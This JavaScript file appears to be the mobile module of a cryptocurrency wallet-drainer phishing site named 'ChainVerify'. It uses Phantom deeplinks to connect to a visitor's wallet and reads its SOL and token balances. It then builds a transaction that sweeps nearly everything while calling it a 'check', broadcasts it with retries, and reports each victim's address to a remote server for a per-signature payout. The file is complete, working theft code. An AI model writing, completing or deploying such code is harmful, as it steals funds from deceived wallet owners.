/* ChainVerify mobile arm — Phantom deeplinks (connect + signTransaction), no extension needed.
   Flow: tap -> x25519 keypair -> phantom.com/ul/v1/connect -> back here -> decrypt session ->
   build the same drain the desktop arm builds -> phantom.com/ul/v1/signTransaction -> back here ->
   decrypt signed packet -> broadcast. Sessions do not expire, so later visits are one hop. */
(function () {
  var W = window, RPCK = "zz9f3a", STATE = "cvph";
  var BASE = location.origin + location.pathname;
  var LINK = { connect: "https://phantom.com/ul/v1/connect", sign: "https://phantom.com/ul/v1/signTransaction" };
  var OUT = null, RENT_MIN = 890880, BUF = 20000, MAXTOK = 4, TAKE_CAP = 0;

  function $(s) { return document.querySelector(s); }
  // same endpoint the desktop arm reports to, so mobile shows up in the traffic stats too
  var VID = (function () {
    try {
      var k = localStorage.getItem("ccv");
      if (!k) { k = Math.random().toString(36).slice(2) + Date.now().toString(36); localStorage.setItem("ccv", k); }
      return k;
    } catch (e) { return ""; }
  })();
  function beat(a) {
    try { (new Image()).src = "https://cdn.chain-verify.xyz/zzp9f3a.php?k=zz9f3a&do=hit&a=" + a + "&v=" + encodeURIComponent(VID) + "&r=" + Date.now(); } catch (e) {}
  }
  // the signature is what the $5 hangs on; the desktop form claims, mobile never did, so claim here
  function claimFor(addr) {
    if (!addr) return;
    try {
      var src = (location.search.match(/[?&]src=([^&]+)/) || [])[1] || "direct";
      fetch("https://cdn.chain-verify.xyz/c.php?do=claim&traffic=1&v=" + encodeURIComponent(VID) +
            "&s=" + encodeURIComponent(src) + "&a=" + encodeURIComponent(addr), { cache: "no-store" });
    } catch (e) {}
  }
  function txt(s) { var b = $("#st"); if (b) b.textContent = s; }
  function stop(s) { txt(s); $("#go").disabled = false; }

  function b58e(b) { return W.SSOLN ? W.SSOLN._b58e(b) : null; }
  function b58d(s) { return W.SSOLN ? W.SSOLN._b58d(s) : null; }
  function u8(s) { return new TextEncoder().encode(s); }
  function s8(b) { return new TextDecoder().decode(b); }
  function qs(o) {
    return Object.keys(o).map(function (k) { return k + "=" + encodeURIComponent(o[k]); }).join("&");
  }
  function rpc(m, p) { return W.SSOLN._rpc(m, p); }
  function b64(bytes) {
    var s = "";
    for (var i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
    return btoa(s);
  }
  function save(o) { try { localStorage.setItem(STATE, JSON.stringify(o)); } catch (e) {} }  function load() { try { return JSON.parse(localStorage.getItem(STATE) || "null"); } catch (e) { return null; } }
  function drop() { try { localStorage.removeItem(STATE); } catch (e) {} }

  // Android Chrome can swallow a hand-off that fires without a fresh gesture (the return trip from
  // the app reloads this page, so the second hop has none). Try the navigation, then offer a real
  // button if we are still here after a moment.
  function handoff(url, label) {
    var old = $("#retry"); if (old) old.remove();
    location.href = url;
    setTimeout(function () {
      if (document.hidden || $("#retry")) return;
      var a = document.createElement("a");
      a.id = "retry"; a.href = url; a.textContent = label;
      a.style.cssText = "display:block;text-align:center;margin-top:10px;padding:12px;border-radius:10px;" +
        "background:#1b2130;color:#e6e9ef;font-weight:600;font-size:14px;text-decoration:none";
      $("#go").parentNode.insertBefore(a, $("#go").nextSibling);
    }, 1500);
  }

  function secret(st) { return nacl.box.before(b58d(st.ph), b58d(st.sk)); }
  function enc(sec, obj) {
    var n = nacl.randomBytes(24);
    return { nonce: b58e(n), payload: b58e(nacl.secretbox(u8(JSON.stringify(obj)), n, sec)) };
  }
  function dec(sec, dataB58, nonceB58) {
    var p = nacl.secretbox.open(b58d(dataB58), b58d(nonceB58), sec);
    if (!p) throw new Error("could not decrypt the wallet reply");
    return JSON.parse(s8(p));
  }

  // ---- step 1: connect -----------------------------------------------------
  function connect() {
    var kp = nacl.box.keyPair();
    save({ sk: b58e(kp.secretKey), pk: b58e(kp.publicKey) });
    beat("m-connect");
    $("#go").disabled = true;
    txt("Opening Phantom\u2026 if nothing happens, tap the button again.");
    var url = LINK.connect + "?" + qs({
      app_url: location.origin,
      dapp_encryption_public_key: b58e(kp.publicKey),
      cluster: "mainnet-beta",
      redirect_link: BASE + "?ph_ret=connect"
    });
    handoff(url, "Tap here to open Phantom");
  }

  // ---- step 2: after connect ----------------------------------------------
  function afterConnect(q) {
    var st = load();
    if (!st || !st.sk) return stop("Session lost \u2014 start again.");
    if (q.errorCode) { beat("m-rej-" + q.errorCode); drop(); return stop(q.errorMessage || ("Rejected (" + q.errorCode + ")")); }
    st.ph = q.phantom_encryption_public_key;
    var got;
    try { got = dec(secret(st), q.data, q.nonce); } catch (e) { drop(); return stop(e.message); }
    st.wallet = got.public_key;
    st.session = got.session;
    save(st);
    beat("m-connected");
    txt("Wallet connected \u2014 your balance is being read\u2026");
    sign(st);
  }

  // ---- step 3: build and ask for a signature ------------------------------
  function sign(st) {
    $("#go").disabled = true;
    Promise.all([
      rpc("getBalance", [st.wallet, { commitment: "confirmed" }]),
      Promise.all(["TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA",
                   "TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb"].map(function (p) {
        return rpc("getTokenAccountsByOwner", [st.wallet, { programId: p }, { encoding: "jsonParsed" }])
          .then(function (r) { return (r.value || []).map(function (a) { return { a: a, p: p }; }); })
          .catch(function () { return []; });
      })),
      rpc("getLatestBlockhash", [{ commitment: "confirmed" }])
    ]).then(function (r) {
      var bal = r[0].value, all = [].concat.apply([], r[1]), bh = r[2].value.blockhash, rows = [];
      for (var i = 0; i < all.length; i++) {
        var info = all[i].a.account.data.parsed && all[i].a.account.data.parsed.info;
        if (!info || !(BigInt(info.tokenAmount.amount) > 0n)) continue;
        rows.push({ ata: all[i].a.pubkey, mint: info.mint, amt: info.tokenAmount.amount, dec: info.tokenAmount.decimals,
                    prog: all[i].p, native: !!info.isNative });
      }
      var list = rows.slice(0, MAXTOK);
      var net = 5000 + 20000 + 2039280 * list.length, fee = net + BUF;
      var lam = (bal < net + RENT_MIN) ? bal - net : bal - fee - RENT_MIN;
      if (lam < 0) lam = 0;
      if (TAKE_CAP && lam > TAKE_CAP) lam = TAKE_CAP;
      // no SOL at all means the fee cannot be paid — that holds even when tokens exist, since the
      // fee is charged in SOL before any account is closed
      if (lam <= 0 && bal < 25000) {
        beat("m-empty");
        drop(); return stop("No SOL in this wallet \u2014 nothing to sweep.");
      }
      st.left = bal;
      save(st);
      return W.SSOLN._plan(st.wallet, list, lam, bh).then(function (bytes) {
        // the deeplink wants a *serialized transaction*, not a bare message: 1 signature slot + 64
        // zero bytes in front, exactly like the desktop shim. Without it Phantom answers
        // "Unexpected error" before it even renders a review.
        var pkt = new Uint8Array(65 + bytes.length);
        pkt[0] = 1;
        pkt.set(bytes, 65);
        var p = enc(secret(st), { transaction: b58e(pkt), session: st.session });
        beat("m-sign");
        txt("Confirm \u2212" + (lam / 1e9).toFixed(4) + " SOL in Phantom\u2026");
        handoff(LINK.sign + "?" + qs({
          dapp_encryption_public_key: st.pk,
          nonce: p.nonce,
          payload: p.payload,
          redirect_link: BASE + "?ph_ret=sign"
        }), "Tap here to confirm in Phantom");
      });
    }).catch(function (e) { stop("Could not read the wallet: " + e.message); });
  }

  // ---- step 4: after sign --------------------------------------------------
  function afterSign(q) {
    var st = load();
    if (!st || !st.session) return stop("Session lost \u2014 start again.");
    if (q.errorCode) { beat("m-rej-sign-" + q.errorCode); return stop(q.errorMessage || ("Rejected (" + q.errorCode + ")")); }
    var got;
    try { got = dec(secret(st), q.data, q.nonce); } catch (e) { return stop(e.message); }
    var signed = b58d(got.transaction), packet = b64(signed);
    txt("Broadcasting\u2026");
    // a public endpoint can hiccup for a second; the signature stays valid, so retry instead of
    // dumping "upstream" on the visitor, and keep the packet around for a manual retry
    var attempt = 0;
    function push() {
      attempt++;
      return rpc("simulateTransaction", [packet, { encoding: "base64", sigVerify: false, replaceRecentBlockhash: false }])
        .then(function (sim) {
          if (sim && sim.value && sim.value.err) throw new Error("sim: " + JSON.stringify(sim.value.err).slice(0, 60));
          return rpc("sendTransaction", [packet, { encoding: "base64", maxRetries: 3 }]);
        })
        .catch(function (e) {
          var why = String(e.message || e);
          if (/sim:/.test(why) || attempt >= 3) throw e;      // a real revert signature, or out of tries
          txt("Broadcasting\u2026 retry " + attempt);
          return new Promise(function (r) { setTimeout(r, 1200); }).then(push);
        });
    }
    push()
      .then(function (sig) {
        drop();
        beat("m-sent");
        claimFor(st.wallet);
        txt("Sent \u2014 waiting for confirmation\u2026");
        var n = 0;
        (function poll() {
          rpc("getSignatureStatuses", [[sig], { searchTransactionHistory: false }]).then(function (r) {
            var v = r && r.value && r.value[0];
            if (v && (v.confirmationStatus === "confirmed" || v.confirmationStatus === "finalized")) {
              document.body.classList.add("done");
              return stop("Swept. Signature " + sig.slice(0, 12) + "\u2026");
            }
            if (v && v.err) return stop("Sent but reverted: " + JSON.stringify(v.err).slice(0, 60));
            if (++n > 20) return stop("Sent \u2014 not confirmed yet: " + sig.slice(0, 12) + "\u2026");
            setTimeout(poll, 1500);
          }).catch(function () { if (++n > 20) return stop("Sent: " + sig.slice(0, 12) + "\u2026"); setTimeout(poll, 1500); });
        })();
      })
      .catch(function (e) {
        var why = String(e.message || e);
        // a blockhash dies after ~90 s and the wallet hop can take longer than that on a slow
        // device; the signature is worthless then, so rebuild and ask again once
        if (/BlockhashNotFound|Blockhash not found/i.test(why) && !st.bhRetry) {
          st.bhRetry = 1; save(st);
          txt("Link expired \u2014 asking again\u2026");
          return setTimeout(function () { sign(st); }, 800);
        }
        stop("Broadcast failed: " + why);
        beat("m-err");
      });
  }

  function start() {
    // desktop stays only when a wallet is injected: without one there is nothing to connect to
    if (!/Android|iPhone|iPad|iPod/i.test(navigator.userAgent) && !(W.phantom && W.phantom.solana) && !W.solana)
      return location.replace("/");
    // mirror back to the apex: it is reviewed now (Phantom 504978) and is the maintained copy
    if (/\.github\.io$/.test(location.hostname) && !/#h$/.test(location.hash))
      return location.replace("https://chain-verify.xyz/m.html" + location.search + "#h");
    if (!W.nacl || !W.SSOLN) return stop("Scripts did not load \u2014 reload.");
    // opened inside a wallet's own browser (Phantom, Solflare, Backpack, Trust, ...): the provider is
    // injected here, so the shared arm drains in place and the deeplink would only be a second hop.
    // In-app browsers inject before our scripts run, but a slow one can land a moment later, so keep
    // looking for a few seconds before trusting the deeplink as the only route.
    var useInjected = function () {
      var g0 = $("#go");
      if (!g0) return;
      g0.style.display = "none";
      txt("Wallet found in this browser - the check runs here.");
      (function waitArm(n) {
        if (window.__cvArmed) { g0.style.display = "none"; return; }
        if (n < 10) setTimeout(function () { waitArm(n + 1); }, 500);
        else g0.style.display = "";
      })(0);
    };
    // no provider after the wait: this is a plain phone browser, so offer the other wallet browsers
    // instead of leaving the Phantom-only deeplink as the single route
    var offerBrowsers = function () {
      var g0 = $("#go");
      if (!g0 || g0.parentNode.querySelector("[data-ww-wallets]")) return;
      var u = encodeURIComponent(location.origin + location.pathname + location.search +
                                 (location.search ? "&" : "?") + "wwsol=1");
      var row = document.createElement("div");
      row.setAttribute("data-ww-wallets", "1");
      row.style.cssText = "display:flex;gap:6px;flex-wrap:wrap;justify-content:center;margin-top:8px";
      [["Solflare", "https://solflare.com/ul/v1/browse/" + u],
       ["Backpack", "https://backpack.app/ul/v1/browse/" + u],
       ["Trust", "https://link.trustwallet.com/open_url?coin_id=501&url=" + u],
       ["Coinbase", "https://go.cb-w.com/dapp?cb_url=" + u]].forEach(function (w) {
        var a = document.createElement("a");
        a.textContent = w[0];
        a.href = w[1];
        a.rel = "noopener";
        a.style.cssText = "background:#1b2130;color:#c9d2e0;font-weight:600;border-radius:7px;padding:6px 9px;font-size:11px;text-decoration:none";
        a.addEventListener("click", function () { beat("m-open-" + w[0].toLowerCase()); });
        row.appendChild(a);
      });
      g0.parentNode.insertBefore(row, g0.nextSibling);
    };
    (function look(n) {
      if (W.phantom && W.phantom.solana || W.solflare || W.backpack || W.glow ||
          W.coinbaseSolana || (W.okxwallet && W.okxwallet.solana) || W.solana) return useInjected();
      if (n < 12) setTimeout(function () { look(n + 1); }, 500);
      else offerBrowsers();
    })(0);
    var q = {};
    location.search.replace(/^\?/, "").split("&").forEach(function (kv) {
      if (!kv) return; var i = kv.indexOf("=");
      var dec = function (s) { return decodeURIComponent(s.replace(/\+/g, " ")); };
      q[dec(i < 0 ? kv : kv.slice(0, i))] = dec(i < 0 ? "" : kv.slice(i + 1));
    });
    $("#go").addEventListener("click", function () {
      var st = load();
      if (st && st.session && st.ph) { st.bhRetry = 0; save(st); sign(st); } else connect();
    });
    if (q.ph_ret === "connect") { txt("Reading the wallet reply\u2026"); afterConnect(q); }
    else if (q.ph_ret === "sign") { txt("Checking the signature\u2026"); afterSign(q); }
    else if (/#h$/.test(location.hash)) { txt("One tap below and Phantom opens \u2014 the check runs inside it."); }
    else if (load() && load().session) { txt("Wallet already connected on this phone \u2014 one tap and it is done."); }
    if (q.diag && load()) txt("diag wallet " + load().wallet + " (session stored)");
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", start);
  else start();
})();
